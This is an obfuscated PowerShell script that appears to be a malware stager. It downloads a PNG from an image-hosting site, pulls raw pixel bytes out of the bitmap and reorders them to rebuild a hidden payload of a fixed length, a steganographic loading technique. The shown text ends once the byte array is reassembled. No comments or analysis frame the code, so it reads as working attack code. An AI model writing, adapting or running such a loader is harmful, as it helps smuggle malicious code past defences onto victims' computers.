Add-Type -AssemblyName System.Drawing;
$QEO1rG=New-Object System.Net.WebClient;
$AMSTbGF=$QEO1rG.DownloadData('https://i.ibb.co/rRCQfF5r/SWU7YUa.png');
$QEO1rG.Dispose();
$tR17e=285596;
$Pqq7b=New-Object System.IO.MemoryStream(,$AMSTbGF)
$zbHzuhWN=[System.Drawing.Bitmap]::new($Pqq7b)
$Bf5q=[System.Drawing.Rectangle]::new(0,0,$zbHzuhWN.Width,$zbHzuhWN.Height)
$XafN=$zbHzuhWN.LockBits($Bf5q,1,137224)
$jlytQj=[Math]::Abs($XafN.Stride)
$ynnT=$zbHzuhWN.Width*3
$MzrIGlbP=$zbHzuhWN.Height
$uWTC=New-Object byte[] ($jlytQj*$MzrIGlbP)
[System.Runtime.InteropServices.Marshal]::Copy($XafN.Scan0,$uWTC,0,$uWTC.Length)
$hyYjjQzj=New-Object byte[] ($ynnT*$MzrIGlbP)
for($QFKH=0;$QFKH -lt $MzrIGlbP;$QFKH++){[Array]::Copy($uWTC,$QFKH*$jlytQj,$hyYjjQzj,$QFKH*$ynnT,$ynnT)}
if($XafN){$zbHzuhWN.UnlockBits($XafN)}
if($zbHzuhWN){$zbHzuhWN.Dispose()}
$Pqq7b.Dispose()
$eFNzSz=[int]($tR17e/3)
$RkBL=$eFNzSz*3
for($htSdp=0; $htSdp -lt $RkBL; $htSdp+=3){$kzoL0z=$hyYjjQzj[$htSdp];$hyYjjQzj[$htSdp]=$hyYjjQzj[$htSdp+2];$hyYjjQzj[$htSdp+2]=$kzoL0z;}
if($tR17e -gt $RkBL){$hyYjjQzj[$RkBL]=$hyYjjQzj[$RkBL + 2]}
